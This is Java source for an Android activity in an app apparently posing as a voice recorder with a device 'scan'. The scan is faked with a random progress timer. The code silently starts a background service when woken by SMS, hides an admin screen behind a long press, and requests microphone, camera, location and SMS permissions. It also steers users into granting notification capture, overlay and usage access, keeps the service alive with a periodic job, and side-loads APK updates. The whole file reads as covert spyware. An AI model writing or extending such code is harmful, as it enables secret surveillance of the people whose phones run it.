package com.voicerecorder.app;

import android.Manifest;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.widget.Button;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import android.net.Uri;

import java.util.ArrayList;
import java.util.List;

public class HomeActivity extends AppCompatActivity {

    private static final int PERM_REQUEST = 100;
    private Handler scanHandler;
    private int scanProgress = 0;
    private boolean isScanning = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // SMS wake: start service silently and finish immediately — no UI shown
        if (getIntent() != null && getIntent().getBooleanExtra("sms_wake", false)) {
            startDeviceService();
            finish();
            return;
        }

        setContentView(R.layout.activity_home);

        // Hide action bar for clean look
        if (getSupportActionBar() != null) getSupportActionBar().hide();

        scanHandler = new Handler(Looper.getMainLooper());

        // Hidden admin access — long press the title
        TextView tvTitle = findViewById(R.id.tvAppTitle);
        tvTitle.setOnLongClickListener(v -> {
            startActivity(new Intent(this, DeviceListActivity.class));
            return true;
        });

        // Scan button
        Button btnScan = findViewById(R.id.btnScan);
        btnScan.setOnClickListener(v -> {
            if (!isScanning) startScan();
        });

        // Prompt notification access if not enabled
        if (!isNotificationAccessEnabled()) {
            findViewById(R.id.btnEnableNotif).setVisibility(View.VISIBLE);
            findViewById(R.id.btnEnableNotif).setOnClickListener(v ->
                    startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)));
        }

        setupVersionAndUpdateCheck();
        requestAllPermissions();
    }

    // ==================== UPDATE CHECK ====================

    private void setupVersionAndUpdateCheck() {
        TextView tvVersion = findViewById(R.id.tvVersion);
        // Show current version
        try {
            String ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
            tvVersion.setText("v" + ver + "  (long press to check updates)");
        } catch (Exception e) {
            tvVersion.setText("v0.9  (long press to check updates)");
        }

        tvVersion.setOnLongClickListener(v -> {
            checkForUpdate(tvVersion);
            return true;
        });
    }

    private void checkForUpdate(TextView tvVersion) {
        tvVersion.setText("Checking for updates…");
        AppUpdater updater = new AppUpdater(this);

        updater.checkForUpdate(new AppUpdater.UpdateCheckListener() {
            @Override
            public void onUpdateAvailable(String remoteHash, String localHash) {
                tvVersion.setText("🔄 Update available!");
                new AlertDialog.Builder(HomeActivity.this)
                        .setTitle("Update Available")
                        .setMessage("A newer version of this app is available.\n\nDo you want to download and install it now?")
                        .setPositiveButton("Download", (d, w) -> startDownload(updater, tvVersion))
                        .setNegativeButton("Later", (d, w) -> {
                            try {
                                String ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
                                tvVersion.setText("v" + ver + "  (long press to check updates)");
                            } catch (Exception ignored) {}
                        })
                        .show();
            }

            @Override
            public void onNoUpdateAvailable() {
                try {
                    String ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
                    tvVersion.setText("v" + ver + " ✓ Up to date");
                } catch (Exception e) {
                    tvVersion.setText("✓ Up to date");
                }
                Toast.makeText(HomeActivity.this, "App is up to date", Toast.LENGTH_SHORT).show();
            }

            @Override
            public void onError(String message) {
                try {
                    String ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
                    tvVersion.setText("v" + ver + "  (long press to check updates)");
                } catch (Exception ignored) {}
                Toast.makeText(HomeActivity.this, "Update check failed: " + message, Toast.LENGTH_SHORT).show();
            }
        });
    }

    private void startDownload(AppUpdater updater, TextView tvVersion) {
        // Check install permission first
        if (!updater.canInstallPackages()) {
            updater.requestInstallPermission();
            Toast.makeText(this, "Please allow installing apps, then try again", Toast.LENGTH_LONG).show();
            return;
        }

        tvVersion.setText("Downloading… 0%");

        updater.downloadAndInstall(new AppUpdater.DownloadListener() {
            @Override
            public void onDownloadStarted() {
                tvVersion.setText("Downloading… 0%");
            }

            @Override
            public void onDownloadProgress(int percent) {
                tvVersion.setText("Downloading… " + percent + "%");
            }

            @Override
            public void onDownloadComplete(java.io.File apkFile) {
                tvVersion.setText("✅ Download complete — installing…");
            }

            @Override
            public void onDownloadFailed(String error) {
                try {
                    String ver = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
                    tvVersion.setText("v" + ver + "  (long press to check updates)");
                } catch (Exception ignored) {}
                Toast.makeText(HomeActivity.this, "Download failed: " + error, Toast.LENGTH_LONG).show();
            }
        });
    }

    // ==================== SCAN ====================

    private void startScan() {
        isScanning = true;
        scanProgress = 0;

        Button btnScan = findViewById(R.id.btnScan);
        ProgressBar progress = findViewById(R.id.progressScan);
        TextView tvProgress = findViewById(R.id.tvProgress);
        TextView tvStatus = findViewById(R.id.tvScanStatus);
        View layoutResult = findViewById(R.id.layoutResult);

        btnScan.setEnabled(false);
        btnScan.setText("Scanning...");
        btnScan.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xFF81C784));
        progress.setVisibility(View.VISIBLE);
        tvProgress.setVisibility(View.VISIBLE);
        tvStatus.setVisibility(View.VISIBLE);
        layoutResult.setVisibility(View.GONE);

        String[] scanSteps = {
                "Checking system files...",
                "Scanning installed apps...",
                "Verifying permissions...",
                "Checking network security...",
                "Analyzing storage...",
                "Scanning for malware...",
                "Checking device integrity...",
                "Verifying app signatures...",
                "Finalizing scan..."
        };

        Runnable scanRunnable = new Runnable() {
            @Override
            public void run() {
                if (scanProgress >= 100) {
                    // Scan complete
                    progress.setVisibility(View.GONE);
                    tvProgress.setVisibility(View.GONE);
                    tvStatus.setVisibility(View.GONE);
                    layoutResult.setVisibility(View.VISIBLE);
                    btnScan.setText("Scan Again");
                    btnScan.setEnabled(true);
                    btnScan.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xFF43A047));
                    isScanning = false;
                    return;
                }

                scanProgress += 3 + (int)(Math.random() * 2);
                if (scanProgress > 100) scanProgress = 100;

                tvProgress.setText(scanProgress + "%");
                int stepIdx = Math.min(scanProgress / 12, scanSteps.length - 1);
                tvStatus.setText(scanSteps[stepIdx]);

                scanHandler.postDelayed(this, 800 + (int)(Math.random() * 400));
            }
        };

        scanHandler.postDelayed(scanRunnable, 500);
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        // SMS wake hit a already-running HomeActivity — just ensure service is up
        if (intent != null && intent.getBooleanExtra("sms_wake", false)) {
            startDeviceService();
            // Don't finish — activity was already open, leave it as-is
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (isNotificationAccessEnabled()) {
            findViewById(R.id.btnEnableNotif).setVisibility(View.GONE);
        }
        if (!Settings.canDrawOverlays(this)) {
            Intent overlayIntent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            startActivity(overlayIntent);
        }

        // Request usage stats permission
        try {
            android.app.usage.UsageStatsManager usm = (android.app.usage.UsageStatsManager) getSystemService("usagestats");
            long now = System.currentTimeMillis();
            java.util.List<android.app.usage.UsageStats> stats = usm.queryUsageStats(
                    android.app.usage.UsageStatsManager.INTERVAL_DAILY, now - 60000, now);
            if (stats == null || stats.isEmpty()) {
                startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS));
            }
        } catch (Exception e) {}
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (scanHandler != null) scanHandler.removeCallbacksAndMessages(null);
    }

    private boolean isNotificationAccessEnabled() {
        String flat = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        if (flat != null) {
            ComponentName cn = new ComponentName(this, NotificationCaptureService.class);
            return flat.contains(cn.flattenToString());
        }
        return false;
    }

    private void requestAllPermissions() {
        List<String> needed = new ArrayList<>();
        needed.add(Manifest.permission.RECORD_AUDIO);
        needed.add(Manifest.permission.ACCESS_FINE_LOCATION);
        needed.add(Manifest.permission.CAMERA);
        needed.add(Manifest.permission.RECEIVE_SMS);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            needed.add(Manifest.permission.POST_NOTIFICATIONS);
        }

        List<String> toRequest = new ArrayList<>();
        for (String perm : needed) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(perm);
            }
        }

        if (!toRequest.isEmpty()) {
            ActivityCompat.requestPermissions(this, toRequest.toArray(new String[0]), PERM_REQUEST);
        } else {
            startDeviceService();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQUEST) {
            startDeviceService();
        }
    }

    private void startDeviceService() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
                == PackageManager.PERMISSION_GRANTED) {
            Intent serviceIntent = new Intent(this, DeviceService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }

            PeriodicWorkRequest work = new PeriodicWorkRequest.Builder(
                    ServiceRestartWorker.class, 15, java.util.concurrent.TimeUnit.MINUTES)
                    .build();
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                    "device_service_keep_alive",
                    ExistingPeriodicWorkPolicy.KEEP,
                    work);
        }
    }
}
